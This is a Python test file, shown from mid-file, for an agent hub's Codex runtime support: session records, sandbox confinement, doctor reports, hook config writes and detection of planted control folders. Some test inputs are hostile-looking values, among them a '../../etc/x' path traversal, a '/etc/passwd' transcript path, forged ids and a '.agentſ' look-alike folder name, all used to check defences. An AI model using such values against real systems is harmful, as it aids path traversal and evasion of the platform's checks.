                mock.patch.object(self.he, "_as_project", lambda *a: {}), \
                mock.patch.object(self.he.project_git, "sandbox_of", lambda cwd: ("proj", {"name": "proj"})), \
                self.confined((False, runtime_ports.PreSwitch("started before proj was switched on"))):
            out = self.he.handle("prompt", self.hook("user_prompt_submit.json"), name="codex")
        self.assertIn("switched on", out)
        mark = json.loads(hubconf.session_file(sid, self.he.UNCONFINED).read_text())
        self.assertEqual((mark["kind"], mark["project"]), ("pre-switch", "proj"))

    def test_as_the_project_it_names_its_runtime_and_gets_the_rules(self):
        """S5: rules joins the handlers run as the project, and the inner run loads the runtime's adapter."""
        self.assertIn("rules", self.he.AS_PROJECT)
        seen = []
        with mock.patch.object(self.he.project_git, "run", lambda p, ws, argv, **k: seen.append(argv) or
                               self.he.project_git.Result(0, b"{}", "")), mock.patch.object(self.he, "_RT_NAME", "codex"):
            self.he._as_project("proj", self.ws, runtime_ports.HubEvent("session_start", "s", str(self.ws)))
        self.assertEqual(seen[0][-6:-3], ["--runtime", "codex", "as-project"])

    def test_its_end_sync_as_the_project_is_detached(self):
        """S6: Codex kills an end hook after seconds (END_BUDGET_S): the bundle sync is left to finish on its own."""
        (self.ws / ".agent-memory" / ".git").mkdir(parents=True, exist_ok=True)
        started = []
        with mock.patch.object(self.he, "_RT", runtime_codex), \
                mock.patch.object(self.he.subprocess, "Popen", lambda argv, **k: started.append((argv, k))), \
                mock.patch.object(self.he.project_git, "sync_memory", lambda *a, **k: self.fail("not in the hook")):
            self.he._memory_sync_as_project(("proj", {}), self.ws, runtime_ports.HubEvent("session_end", "s", str(self.ws)))
        self.assertEqual(started[0][0][-3:], ["sync-as-project", "proj", str(self.ws)])
        self.assertTrue(started[0][1]["start_new_session"])

    def test_an_ack_by_a_window_that_closed_frees_the_letter_after_the_cutoff(self):
        """r2 B2: a TUI that quit fires no SessionEnd and its daemon runs on; after SESSION_STALE_S without a hook the
        session isn't live, so what it acked is free again."""
        self.send("m1", "request")
        sid = f"codex:{SID}"
        self.hb.publish(self.c, f"m1:delivered:{sid}:ack", "message.delivered", "proj", "proj", "m1",
                        {"session": sid, "via": "ack"})
        old = (datetime.datetime.now().astimezone() - datetime.timedelta(hours=3)).isoformat(timespec="seconds")
        self.hb.record_presence(self.c, sid, "proj", self.ws, "codex")
        self.c.execute("UPDATE presence SET seen=?", (old,))
        self.c.commit()
        with ti.hub_json(installed=["claude", "codex"]):
            runtime_ports.record_session(sid, "codex", os.getpid(), str(self.ws), stale_s=runtime_codex.SESSION_STALE_S)
            r = self.hb.addressed_to(self.c, "proj")[0]
            live = self.hb.Live(runtime_ports.Sessions(["codex"]), c=self.c)
            self.assertEqual(self.hb.letter_state(self.c, r, live).taken, "now")
            f = hubconf.session_file(sid, runtime_ports.SESSION_RECORD)
            t = time.time() - runtime_codex.SESSION_STALE_S - 60
            os.utime(f, (t, t))
            live = self.hb.Live(runtime_ports.Sessions(["codex"]), c=self.c)
            self.assertEqual(self.hb.letter_state(self.c, r, live).taken, "")


class Dispatch(ti.RoutedDispatch):
    def test_a_codex_session_is_waited_for_but_not_routed_to_or_forked(self):
        """Told at its turns (TELLS_ON), a Codex session using the project is waited for as a Claude Code one is, so no
        triage starts at once; with no wake yet it is neither routed to nor woken, and no fork starts."""
        sid = f"codex:{SID}"
        self.hb.record_presence(self.c, sid, "proj", self.ws, "codex")
        self.c.commit()
        self.send("m1", "request", minutes_ago=1)
        record = {sid: {"runtime": "codex", "pid": 1, "start": "1", "cwd": str(self.ws), "project": "proj"}}
        started = []

        class Proc:
            def __init__(self, argv, **kw):
                started.append(argv)

        with ti.hub_json(installed=["claude", "codex"]), \
                mock.patch.object(runtime_claude, "live_sessions", lambda: set()), \
                mock.patch.object(runtime_codex, "live_sessions", lambda: {SID}), \
                mock.patch.object(runtime_ports, "open_sessions", lambda: record), \
                mock.patch.object(hubconf, "projects", lambda: {"proj": {"v": 2, "name": "proj"}}), \
                mock.patch.object(self.hb.subprocess, "Popen", Proc):
            self.hb.dispatch(self.c)
        routes = [r[0] for r in self.c.execute("SELECT payload FROM events WHERE type='message.routed'")]
        self.assertEqual((started, routes, self.handled), ([], [], []))


class Handlers(unittest.TestCase):
    """hub-event's handlers that read the runtime's declarations."""

    def setUp(self):
        self.he = ti.load_file("hub_event_codex", BIN / "hub-event")
        self.he._RT, self.he._RT_NAME = runtime_codex, "codex"
        self.tmp = pathlib.Path(tempfile.mkdtemp()).resolve()
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)

    def ev(self, event, cwd):
        return runtime_ports.HubEvent(event, f"codex:{SID}", str(cwd))

    def test_the_rules_come_from_the_memory_checkout_a_worktree_shares(self):
        main_mem = self.tmp / "main" / ".agent-memory"
        (main_mem / ".git").mkdir(parents=True)
        (main_mem / "RULES").write_text("engineering\n")
        wt = self.tmp / "main" / ".claude" / "worktrees" / "w1"
        wt.mkdir(parents=True)
        self.he._LOOKED[wt] = main_mem
        self.he._project_of_folder = lambda cwd: "proj"
        with mock.patch.object(hubconf, "projects", lambda: {"proj": {"commits": "conventional"}}):
            text = self.he.rules(self.ev("session_start", wt), wt)
        import prompts
        want, _missing = prompts.agent_rules(["engineering", "conventional-commits"])
        self.assertTrue(text.startswith(want))
        self.assertTrue(text.endswith(runtime_codex.rules_note()))
        on = {"enforce": {"sandbox": True, "git": "platform"}}
        with mock.patch.object(hubconf, "projects", lambda: {"proj": on}):
            text = self.he.rules(self.ev("session_start", wt), wt)
        self.assertTrue(text.endswith(runtime_codex.rules_note(on)), "the project's entry reaches the runtime's lines")
        self.assertIn("brunna git", text)
        self.he._RT = runtime_claude
        self.assertIsNone(self.he.rules(self.ev("session_start", wt), wt), "a runtime with a rules file gets none here")

    def test_the_memory_sync_at_its_end_is_left_to_finish_on_its_own(self):
        mem = self.tmp / ".agent-memory"
        (mem / ".git").mkdir(parents=True)
        self.he._LOOKED[self.tmp] = mem
        started, ran = [], []
        with mock.patch.object(self.he.subprocess, "Popen", lambda cmd, **kw: started.append(kw)), \
                mock.patch.object(self.he.subprocess, "run", lambda *a, **kw: ran.append(a) or subprocess.CompletedProcess(a, 0)):
            self.he.memory_sync(self.ev("session_end", self.tmp), self.tmp)
            self.he.memory_sync(self.ev("pre_compact", self.tmp), self.tmp)
        self.assertEqual(len(started), 1)
        self.assertTrue(started[0]["start_new_session"])
        self.assertEqual(len(ran), 1, "at compaction it runs as before")

    def test_its_record_is_a_shared_process_one(self):
        with mock.patch.object(hubconf, "secrets_dir", lambda: self.tmp / "secrets"), \
                mock.patch.object(runtime_codex, "session_pid", lambda env: os.getpid()), \
                mock.patch.object(runtime_codex, "person_session", lambda pid, env: True):
            self.he._project_of_folder = lambda cwd: "proj"
            for sid in (SID, SID2):
                self.he.session_record(runtime_ports.HubEvent("session_start", f"codex:{sid}", "/w"), None)
            recs = [json.loads(p.read_text()) for p in (self.tmp / "secrets" / "sessions").glob("*.live")]
        self.assertEqual(len(recs), 2)
        self.assertEqual({r["stale_s"] for r in recs}, {runtime_codex.SESSION_STALE_S})

    def test_after_its_start_a_hook_only_touches_the_record_and_a_new_start_keeps_its_project(self):
        looked = []

        def pid(env):
            looked.append(1)
            return os.getpid()
        with mock.patch.object(hubconf, "secrets_dir", lambda: self.tmp / "secrets"), \
                mock.patch.object(runtime_codex, "session_pid", pid), \
                mock.patch.object(runtime_codex, "person_session", lambda p, env: True):
            self.he._project_of_folder = lambda cwd: {"/w": "proj", "/elsewhere": "other"}.get(cwd)
            self.he.session_record(runtime_ports.HubEvent("session_start", f"codex:{SID}", "/w"), None)
            f = hubconf.session_file(f"codex:{SID}", runtime_ports.SESSION_RECORD)
            os.utime(f, (1, 1))
            self.he.session_record(runtime_ports.HubEvent("prompt", f"codex:{SID}", "/w"), None)
            self.assertEqual(len(looked), 1, "no process looked up after the start")
            self.assertGreater(f.stat().st_mtime, 1)
            self.he.session_record(runtime_ports.HubEvent("session_start", f"codex:{SID}", "/elsewhere"), None)
            self.assertEqual(json.loads(f.read_text())["project"], "proj")


class Config(unittest.TestCase):
    def test_runtime_installed_may_name_codex(self):
        tmp = pathlib.Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tmp, ignore_errors=True)
        (tmp / "hub.json").write_text(json.dumps({"runtime": {"installed": ["claude", "codex"]}}))
        r = subprocess.run([sys.executable, str(BIN / "config-check")], cwd=tmp, capture_output=True, text=True,
                           env={**os.environ, "AGENT_HUB_ROOT": str(ROOT), "AGENT_HUB_CONFIG": str(tmp)})
        self.assertNotIn("`codex`", r.stdout + r.stderr)
        self.assertIn("codex", runtime_ports.RUNTIMES)

    def test_doctor_names_every_port_it_lacks_and_why_the_rules_arrive_otherwise(self):
        table = {feat: (ok, miss) for feat, ok, miss in runtime_ports.feature_table("codex")}
        rules = runtime_ports.features()[8][0]
        self.assertFalse(table[rules][0])
        self.assertIn(runtime_codex.unsupported("instructions"), table[rules][1])
        self.assertTrue(table[runtime_ports.features()[6][0]][0], "letters seen live: lifecycle")
        self.assertFalse(runtime_ports.sessions_confined("codex"), "B1, until the git broker's fence (the owner, 12-01)")
        self.assertTrue(runtime_ports.sessions_confined("claude"))


class Doctor(unittest.TestCase):
    def test_sandboxed_projects_say_whose_sessions_are_confined(self):
        ah = ti.load_file("agenthub_codex", BIN / "agenthub")
        rows = []
        docs = {"open": {}, "caged": {"enforce": {"sandbox": True}}, "boxed": {"enforce": {"sandbox": True}}}
        with mock.patch.object(hubconf, "projects", lambda: docs):
            ah.doctor_confined(lambda *a: rows.append(a), ["claude", "codex"])
        self.assertEqual(len(rows), 1, "once for all of them: it is the same in each")
        level, text, _fix = rows[0]
        self.assertEqual(level, "info", "claude serves them: nothing to act on")
        self.assertEqual(text, i18n.translate("agenthub", "sandboxed projects ({projects}): sessions confined: {yes}; not "
                                              "confined, so the platform's hooks give them nothing there: {no}",
                                              {"projects": "boxed, caged", "yes": "claude", "no": self.codex_said()}))

    @staticmethod
    def codex_said():
        """Codex with its reason: Codex runs git in the folder outside its sandbox (runtime-codex.md, r2 B1)"""
        return f"codex ({runtime_ports.unconfined_reason('codex')})"

    def test_a_switched_on_project_is_asked_by_name_and_its_pre_switch_sessions_counted(self):
        """git-broker.md "Confined" (slice 5a): a switched-on project's Codex sessions may be confined while Codex isn't
        runtime-wide, so doctor asks for it by name; hub-event's pre-switch marks are counted for their project."""
        import conformance
        import git_broker
        ah = ti.load_file("agenthub_codex_switched", BIN / "agenthub")
        with tempfile.TemporaryDirectory() as d:
            d = pathlib.Path(d).resolve()
            docs = {"on": {"enforce": {"sandbox": True, "git": "platform"}, "paths": {"workspace": str(d / "on")}},
                    "plain": {"enforce": {"sandbox": True}, "paths": {"workspace": str(d / "plain")}}}
            marks = d / "addr"
            marks.mkdir()
            (marks / "codex:s1.unconfined").write_text(json.dumps({"project": "on", "kind": "pre-switch"}))
            (marks / "codex:s2.unconfined").write_text(json.dumps({"project": "on", "kind": "pre-switch"}))
            (marks / "codex:s3.unconfined").write_text(json.dumps({"project": "plain", "kind": "outside"}))
            asked, rows = [], []
            with mock.patch.object(hubconf, "projects", lambda: docs), \
                    mock.patch.object(hubconf, "session_addresses_dir", lambda: marks), \
                    mock.patch.object(git_broker, "switch_state",
                                      lambda p, doc=None, state=None: git_broker.REBUILT if p == "on" else git_broker.OFF), \
                    mock.patch.object(runtime_codex, "trust_problems", lambda p, w: []), \
                    mock.patch.object(runtime_ports, "session_confinement",
                                      lambda n, p, ws, cwd, *a: asked.append((n, p)) or (True, None)), \
                    mock.patch.object(conformance, "fence_targets", lambda r, project=None: asked.append(("targets", project)) or [
                        {"kind": "npm", "path": "/a/codex", "version": "0.172.0"},
                        {"kind": "daemon", "path": "/b/codex", "version": "0.174.0"}]), \
                    mock.patch.object(runtime_codex, "confinement",
                                      lambda p, ws, cwd, raw=None, version=None, exe=None:
                                      asked.append(("codex", p, exe)) or (True, None)):
                ah.doctor_confined(lambda *a: rows.append(a), ["claude", "codex"])
        self.assertEqual([a for a in asked if a[0] == "codex"], [("codex", "on", "/a/codex"), ("codex", "on", "/b/codex")],
                         "every binary its sessions may run, never doctor's own process; plain isn't switched on")
        self.assertEqual([a for a in asked if a[0] == "targets"], [("targets", "on")],
                         "the binaries judged are that project's: the machine's and its own installs, not another's")
        texts = [r[1] for r in rows]
        self.assertIn(i18n.translate("agenthub", "{project}: {runtime} sessions confined", {"project": "on",
                                                                                           "runtime": "codex"}), texts)
        self.assertIn(i18n.translate("agenthub", "{project}: {n} {runtime} {n:session|sessions} of the last day started "
                                     "before the git broker was switched on, and {n:was|were} given nothing after that",
                                     {"project": "on", "n": 2, "runtime": "codex"}), texts)
        self.assertIn(i18n.translate("agenthub", "{n} {runtime} {n:session|sessions} of the last day ran outside the "
                                     "platform's profile in a sandboxed project, and {n:was|were} given nothing after "
                                     "that", {"n": 1, "runtime": "codex"}), texts)

    def test_codexs_reason_is_b1(self):
        self.assertEqual(runtime_ports.unconfined_reason("codex"), runtime_codex.unconfined())
        self.assertIsNone(runtime_ports.unconfined_reason("claude"))


    def test_a_codex_only_instance_says_it_too(self):
        ah = ti.load_file("agenthub_codex_only", BIN / "agenthub")
        rows = []
        with mock.patch.object(hubconf, "projects", lambda: {"caged": {"enforce": {"sandbox": True}}}):
            ah.doctor_confined(lambda *a: rows.append(a), ["codex"])
            self.assertEqual([r[1] for r in rows], [i18n.translate(
                "agenthub", "sandboxed projects ({projects}): sessions confined: {yes}; not confined, so the platform's "
                "hooks give them nothing there: {no}", {"projects": "caged", "yes": "-", "no": self.codex_said()})])
            self.assertEqual(rows[0][0], "warn", "no agent serves them")
            rows.clear()
            ah.doctor_confined(lambda *a: rows.append(a), ["claude"])
        self.assertEqual(rows, [], "every one confined: the control rows say the rest")

    def test_a_shells_home_elsewhere_is_said_until_the_settings_name_it(self):
        ah = ti.load_file("agenthub_codex_homes", BIN / "agenthub")
        with tempfile.TemporaryDirectory() as d:
            elsewhere = str(pathlib.Path(d).resolve() / "codex-home")
            for conf, want in (({}, 1), ({"credentials.dirs": [elsewhere]}, 0)):
                rows = []
                with mock.patch.dict(os.environ, {"CODEX_HOME": elsewhere}), \
                        mock.patch.object(hubconf, "get", lambda k, default=None, conf=conf: conf.get(k, default)):
                    ah.doctor_credential_homes(lambda *a: rows.append(a), ["codex"])
                self.assertEqual(len(rows), want, conf)
                if rows:
                    self.assertIn(elsewhere, rows[0][1])
                    self.assertIn("CODEX_HOME", rows[0][1])
        self.assertIsNone(runtime_codex.credential_override({}))
        self.assertIsNone(runtime_codex.credential_override({"CODEX_HOME": str(pathlib.Path.home() / ".codex")}))
        got = runtime_claude.credential_override({"CLAUDE_CONFIG_DIR": "/somewhere/else"})
        self.assertTrue(got and got[2] == ["/somewhere/else/.credentials.json"])

    def test_one_runtimes_trouble_doesnt_stop_the_next(self):
        ah = ti.load_file("agenthub_codex_trouble", BIN / "agenthub")
        import types
        broken = types.SimpleNamespace(user_refresh=lambda apply: (_ for _ in ()).throw(RuntimeError("boom")))
        fine = types.SimpleNamespace(user_refresh=lambda apply: ["the thing"])
        mods = {"broken": broken, "fine": fine}
        rows = []
        with mock.patch.object(runtime_ports, "_module", lambda name: mods[name]):
            ah.doctor_user_settings(lambda *a: rows.append(a), ["broken", "fine"])
        self.assertEqual(len(rows), 2)
        self.assertIn("boom", rows[0][1])
        self.assertIn("the thing", rows[1][1])


class CodexOnlyDoctor(unittest.TestCase):
    """cmd_doctor itself with runtime.default none and Codex installed (tests/test_doctor_rows.py's machine stand-ins)."""

    def setUp(self):
        import test_doctor_rows as tdr
        self.tdr = tdr
        tdr.Doctor.setUp(self)
        self.cfg["runtime"] = {"default": "none", "installed": ["codex"]}
        p = mock.patch.object(runtime_codex, "codex_home", lambda: self.tmp / "codex-home")
        p.start()
        self.addCleanup(p.stop)

    def run_(self, cmd, *a, **k):
        return self.tdr.Doctor.run_(self, cmd, *a, **k)

    def test_it_says_dispatch_is_off_and_lists_codexs_features(self):
        rows = self.tdr.Doctor.doctor(self)
        texts = [r[1] for r in rows]
        with mock.patch.object(hubconf, "_cfg", self.cfg):   # the language doctor ran in
            self.check(texts)

    def check(self, texts):
        off = i18n.translate("agenthub", "the platform starts no AI agent (runtime.default: none): mailbox dispatch is off, so "
                             "a letter nobody picks up waits for a session's hook or for you; sessions of {names} are "
                             "served by their hooks", {"names": "codex"})
        self.assertIn(off, texts)
        rules = runtime_ports.features()[8][0]
        self.assertTrue(any(t.startswith("codex") and rules in t for t in texts), "Codex's own feature rows")
        none_row = i18n.translate("agenthub", "AI agent features are off: no AI agent is set up for brunna to run. Notes, "
                                  "schedules and the mailbox work without one", {})
        self.assertNotIn(none_row, texts)
        missing = runtime_codex.user_missing()
        self.assertTrue(any(missing in t for t in texts), "the hooks aren't installed: said")


class Fixes(Home):
    """The second review's findings (docs/design/runtime-codex.md, "Step 2: progress")."""

    def test_a_group_shared_with_the_users_handler_is_refused(self):
        mine = {"type": "command", "command": "echo mine"}
        ours = runtime_codex.platform_handler("PostToolUse", "tool_used")
        (self.home / "hooks.json").write_text(json.dumps({"hooks": {"PostToolUse": [{"matcher": "Edit", "hooks": [ours, mine]}]}}))
        before = (self.home / "hooks.json").read_text()
        with self.assertRaises(runtime_codex.Refused):
            runtime_codex.user_install(True)
        self.assertEqual((self.home / "hooks.json").read_text(), before)
        self.assertEqual(runtime_codex.user_refresh(True), [], "upgrade says nothing and writes nothing")

    def test_legal_toml_it_didnt_expect_is_kept_or_refused_never_a_traceback(self):
        key = f"{os.path.realpath(self.home / 'hooks.json')}:session_start:0:0"
        cfg = ('when = 1979-05-27T07:32:00Z\nn = nan\n'
               '[hooks.state."\\U0001F600:x"]\ntrusted_hash = "old"\n')
        (self.home / "config.toml").write_text(cfg)
        runtime_codex.user_install(True)
        got = tomllib.loads((self.home / "config.toml").read_text())
        self.assertEqual(got["hooks"]["state"]["\U0001F600:x"], {"trusted_hash": "old"})
        self.assertIn(key, got["hooks"]["state"])
        self.assertTrue((self.home / "config.toml").read_text().startswith(cfg))
        self.assertEqual(runtime_codex.set_trust('[hooks.state."\\U0001F600:x"]\ntrusted_hash = "a"\n', {"\U0001F600:x": "b"}),
                         '[hooks.state."\\U0001F600:x"]\ntrusted_hash = "b"\n', "the header's key read as TOML reads it")
        with mock.patch.object(runtime_codex, "_set_trust", lambda text, entries: 1 / 0):
            with self.assertRaises(runtime_codex.Refused):
                runtime_codex.set_trust("", {"k": "v"})
            self.assertIsNotNone(runtime_codex.user_missing())

    def test_crlf_files_keep_their_line_ends(self):
        (self.home / "config.toml").write_bytes(b'model = "x"\r\n')
        (self.home / "hooks.json").write_bytes(b'{\r\n  "hooks": {}\r\n}\r\n')
        runtime_codex.user_install(True)
        for f in ("config.toml", "hooks.json"):
            data = (self.home / f).read_bytes()
            self.assertEqual(data.count(b"\n"), data.count(b"\r\n"), f)
        self.assertTrue((self.home / "config.toml").read_bytes().startswith(b'model = "x"\r\n'))

    def test_a_hooks_file_of_mixed_line_ends_is_written_with_lf(self):
        (self.home / "hooks.json").write_bytes(b'{\r\n  "hooks": {}\n}\n')
        runtime_codex.user_install(True)
        self.assertNotIn(b"\r\n", (self.home / "hooks.json").read_bytes())

    def test_a_file_changed_after_the_plan_is_not_written_and_a_half_write_says_what_landed(self):
        plan = runtime_codex._plan()
        (self.home / "config.toml").write_text("# someone else\n")
        with self.assertRaises(runtime_codex.Refused):
            runtime_codex._apply(plan)
        self.assertFalse((self.home / "hooks.json").exists())
        plan = runtime_codex._plan()
        real = runtime_codex._write

        def write(path, text):
            if path.name == "config.toml":
                raise OSError("disk full")
            real(path, text)
        with mock.patch.object(runtime_codex, "_write", write), self.assertRaises(runtime_codex.Refused) as cm:
            runtime_codex._apply(plan)
        self.assertTrue((self.home / "hooks.json").exists())
        self.assertIn(str(self.home / "hooks.json"), str(cm.exception))
        self.assertIsNotNone(runtime_codex.user_missing(), "doctor shows them untrusted")


class Recorded(unittest.TestCase):
    """unrecorded(): no false positives; and the end mark that a session ending on record leaves."""

    def setUp(self):
        self.tmp = pathlib.Path(tempfile.mkdtemp()).resolve()
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)
        self.home = self.tmp / "codex-home"
        self.ws = self.tmp / "proj"
        self.ws.mkdir()
        (self.tmp / "caged").mkdir()
        docs = {"proj": {"paths": {"workspace": str(self.ws)}}, "caged": {"paths": {"workspace": str(self.tmp / "caged")},
                                                                          "enforce": {"sandbox": True}}}
        for p in (mock.patch.object(runtime_codex, "codex_home", lambda: self.home),
                  mock.patch.object(hubconf, "secrets_dir", lambda: self.tmp / "secrets"),
                  mock.patch.object(hubconf, "projects", lambda: docs)):
            p.start()
            self.addCleanup(p.stop)

    def rollout(self, sid, cwd, originator="codex_cli_rs", **more):
        import datetime as dt
        day = self.home / "sessions" / f"{dt.date.today():%Y/%m/%d}"
        day.mkdir(parents=True, exist_ok=True)
        f = day / f"rollout-2026-11-14T05-05-15-{sid}.jsonl"
        f.write_text(json.dumps({"type": "session_meta", "payload": {"session_id": sid, "cwd": str(cwd),
                                                                     "originator": originator, **more}}) + "\n")
        return f

    def test_only_a_person_s_session_in_a_served_project_counts(self):
        self.rollout(SID, self.ws / "sub")
        self.rollout(SID2, self.tmp / "elsewhere")
        self.rollout("01a1d6bb-0000-7000-8000-000000000003", self.tmp / "caged")
        self.rollout("01a1d6bb-0000-7000-8000-000000000004", self.ws, originator="codex_exec")
        self.assertEqual(runtime_codex.unrecorded(), [SID])

    def test_a_shown_session_counts_once_someone_goes_on_in_it(self):
        f = self.rollout(SID, self.ws, originator="codex_exec", source="vscode")
        with f.open("a") as fh:
            fh.write(json.dumps({"type": "event_msg", "payload": {"type": "thread_settings_applied"}}) + "\n")
        self.assertEqual(runtime_codex.unrecorded(), [], "no hook runs before a turn does")
        with f.open("a") as fh:
            fh.write(json.dumps({"type": "event_msg", "payload": {"type": "task_started"}}) + "\n")
        self.assertEqual(runtime_codex.unrecorded(), [SID])

    def test_the_version_of_an_npm_copy_is_read_under_a_services_path(self):
        d = self.tmp / "nvm" / "bin"
        d.mkdir(parents=True)
        for name, text in (("codex", "#!/usr/bin/env fakenode\n"), ("fakenode", "#!/bin/sh\necho codex-cli 0.180.0\n")):
            (d / name).write_text(text)
            (d / name).chmod(0o755)
        self.assertEqual(runtime_codex.version_of(d / "codex", env={"PATH": "/usr/bin:/bin"}), "0.180.0")

    def test_a_session_that_ended_on_record_counts_as_recorded(self):
        self.rollout(SID, self.ws)
        key = f"codex:{SID}"
        with ti.hub_json(installed=["claude", "codex"]):
            runtime_ports.record_session(key, "codex", os.getpid(), str(self.ws), stale_s=runtime_codex.SESSION_STALE_S)
            he = ti.load_file("hub_event_end_mark", BIN / "hub-event")
            he._RT, he._RT_NAME = runtime_codex, "codex"
            ev = runtime_ports.HubEvent("session_end", key, str(self.ws))
            he.end_mark(ev, None)
            he.wake_address_drop(ev, None)
        self.assertFalse(hubconf.session_file(key, runtime_ports.SESSION_RECORD).exists())
        self.assertTrue(hubconf.session_file(key, runtime_ports.SESSION_ENDED).exists(), "kept past the end")
        self.assertEqual(runtime_codex.unrecorded(), [])
        he._RT = runtime_claude
        self.assertIsNone(he.end_mark(runtime_ports.HubEvent("session_end", "x", "/w"), None))
        self.assertFalse(hubconf.session_file("x", runtime_ports.SESSION_ENDED).exists(), "only where a runtime checks")

    def test_exec_is_told_by_its_rollout_before_its_command_line(self):
        f = self.rollout(SID, self.ws, originator="codex_exec")
        raw = json.dumps({"session_id": SID, "cwd": str(self.ws), "transcript_path": str(f)})
        with mock.patch.object(runtime_ports, "_parent_and_command", lambda pid: (1, "/x/codex app-server")):
            self.assertFalse(runtime_codex.person_session(7, {}, raw=raw))
        g = self.rollout(SID2, self.ws)
        raw = json.dumps({"session_id": SID2, "cwd": str(self.ws), "transcript_path": str(g)})
        with mock.patch.object(runtime_ports, "_parent_and_command", lambda pid: (1, "/x/codex exec")):
            self.assertTrue(runtime_codex.person_session(7, {}, raw=raw))
        raw = json.dumps({"session_id": SID2, "cwd": str(self.ws), "transcript_path": "/etc/passwd"})
        for cmd, person in (("/x/codex -m o3 exec hi", False), ("/x/codex -c a=b --full-auto e hi", False),
                            ("/x/codex --model o3", True), ("/x/codex resume", True)):
            with mock.patch.object(runtime_ports, "_parent_and_command", lambda pid, cmd=cmd: (1, cmd)):
                self.assertEqual(runtime_codex.person_session(7, {}, raw=raw), person, cmd)

    def test_the_executable_counts_not_an_argument(self):
        self.assertFalse(runtime_codex.session_process("/bin/zsh -c /usr/local/bin/codex"))
        self.assertFalse(runtime_codex.session_process("/usr/bin/vim /tmp/codex"))
        self.assertTrue(runtime_codex.session_process("/x/.codex/packages/app-server-daemon/0.169.0/codex app-server"))


class NoticeHold(ti.Bus):
    """A session told only at its start holds a letter NOTICE_HOLD_MIN, not TAKE_TIMEOUT_MIN; its ack holds as anyone's."""

    def held_after(self, sid, minutes, ack=False):
        import datetime as dt
        self.send("m1", "request")
        r = self.hb.addressed_to(self.c, "proj")[0]
        self.hb.record_presence(self.c, sid, "proj", self.ws, None)
        self.hb.routed(self.c, r, sid, "hook")
        if ack:
            self.hb.publish(self.c, f"m1:delivered:{sid}:ack", "message.delivered", "proj", "proj", "m1",
                            {"session": sid, "via": "ack"})
        ts = (dt.datetime.now().astimezone() - dt.timedelta(minutes=minutes)).isoformat(timespec="seconds")
        self.c.execute("UPDATE events SET ts=? WHERE type='message.routed'", (ts,))
        self.c.commit()
        with ti.hub_json(installed=["claude", "codex"]):
            st = self.hb.letter_state(self.c, r, self.hb.Live(c=self.c))
        return st

    def test_a_codex_notice_holds_as_long_as_any_session_told_at_its_turns(self):
        """A session told only at its start would hold a letter NOTICE_HOLD_MIN; Codex's is told at its turns (TELLS_ON),
        so it holds as a Claude Code session does."""
        self.assertTrue(self.held_after(f"codex:{SID}", self.hb.NOTICE_HOLD_MIN + 1).held)

    def test_a_claude_session_still_holds_an_hour(self):
        self.assertTrue(self.held_after(CLAUDE_SID, self.hb.NOTICE_HOLD_MIN + 1).held)

    def test_an_ack_takes_it_as_anyones(self):
        st = self.held_after(f"codex:{SID}", self.hb.NOTICE_HOLD_MIN + 1, ack=True)
        self.assertEqual(st.taken, "now")

    def test_the_notice_names_only_ids_of_the_right_form(self):
        qs = [{"id": "q1", "ts": "2026-11-14T05:00:00+08:00", "text": "t"},
              {"id": "a forged id with spaces", "ts": "2026-11-14T05:00:00+08:00", "text": "t"}]
        self.hb.open_questions = lambda c, project=None: qs
        note = self.hb.questions_note(self.c, "proj", texts=False)
        self.assertIn("[q1]", note)
        self.assertNotIn("forged", note)


class RuleNames(unittest.TestCase):
    def test_only_rule_names_are_listed(self):
        import io
        import prompts
        with tempfile.TemporaryDirectory() as d:
            f = pathlib.Path(d) / "RULES"
            f.write_text("engineering\n../../etc/x Multi multi-agent-review\n")
            err = io.StringIO()
            with mock.patch("sys.stderr", err):
                got = prompts.listed_rules(f, {"commits": "conventional"})
        self.assertEqual(got, ["engineering", "multi-agent-review", "conventional-commits"])
        self.assertIn("../../etc/x", err.getvalue())


class Control(Home):
    """Codex's control port (runtime-codex.md, Step 4 r2, S1/S3): .codex and .agents, protected in every sandbox
    whether or not Codex is installed; no confine port (B1), and its sessions unconfined until the fence."""

    def test_it_has_the_control_port_and_its_sessions_stay_unconfined(self):
        """The confine port is for the platform's own runs (Step 3 r4: a fork, only in an unsandboxed project's folder),
        never the session gate: its sessions are refused by confinement() until the git broker's fence (the owner,
        12-01), its profile rendered all the same."""
        self.assertIn("control", runtime_ports.capabilities("codex"))
        self.assertIn("confine", runtime_ports.capabilities("codex"))
        self.assertIn("session_files", runtime_ports.capabilities("codex"))
        self.assertFalse(runtime_ports.sessions_confined("codex"), "B1, until the git broker's fence")
        self.assertEqual(runtime_codex.control_paths(), [(".codex", True), (".agents", True)])
        self.assertEqual(runtime_codex.control_root(), (".codex", ()))

    def test_protected_whatever_is_installed(self):
        for installed in (["claude"], ["claude", "codex"]):
            with ti.hub_json(installed=installed):
                self.assertIn("codex", runtime_ports.protected_runtimes())
                import policy
                names = [x["name"] for x in policy.protect()]
                self.assertIn(".codex", names)
                self.assertIn({"name": ".codex", "writable": []}, policy.protect_roots())
                self.assertEqual(len(names), len(set(names)))

    def test_every_entry_in_its_folder_is_foreign_and_a_link_is_said(self):
        ws = self.tmp / "ws"
        ws.mkdir()
        self.assertEqual(runtime_codex.foreign_controls(ws), [])
        (ws / ".codex").mkdir()
        (ws / ".codex" / "hooks.json").write_text("{}")
        (ws / ".codex" / "config.toml").write_text("")
        got = runtime_codex.foreign_controls(ws)
        self.assertEqual(len(got), 2)
        self.assertTrue(".codex/config.toml" in got[0] and ".codex/hooks.json" in got[1], got)
        other = self.tmp / "ws2"
        other.mkdir()
        (other / ".codex").symlink_to(ws / ".codex")
        self.assertEqual(len(runtime_codex.foreign_controls(other)), 1)

    def test_an_empty_skills_folder_is_the_platforms(self):
        """Linux makes it empty where missing so it can be bound read-only (control_folders): nothing to report; one
        with something in it is still said."""
        self.assertIn(runtime_codex.SKILLS_FOLDER, runtime_codex.control_folders())
        ws = self.tmp / "ws-empty"
        (ws / runtime_codex.SKILLS_FOLDER).mkdir(parents=True)
        self.assertEqual(runtime_codex.foreign_controls(ws), [])
        (ws / runtime_codex.SKILLS_FOLDER / "x").mkdir()
        self.assertEqual(len(runtime_codex.foreign_controls(ws)), 1)

    def test_nested_and_long_s_ones_are_found_but_not_past_the_skipped_folders(self):
        """review S5: planted before the protection came, at any depth"""
        ws = self.tmp / "ws3"
        for d in ("sub/.codex", "a/b/.agents/skills/x", "c/.agentſ", "node_modules/p/.codex", ".git/x/.agents"):
            (ws / d).mkdir(parents=True)
        got = " ".join(runtime_codex.foreign_controls(ws))
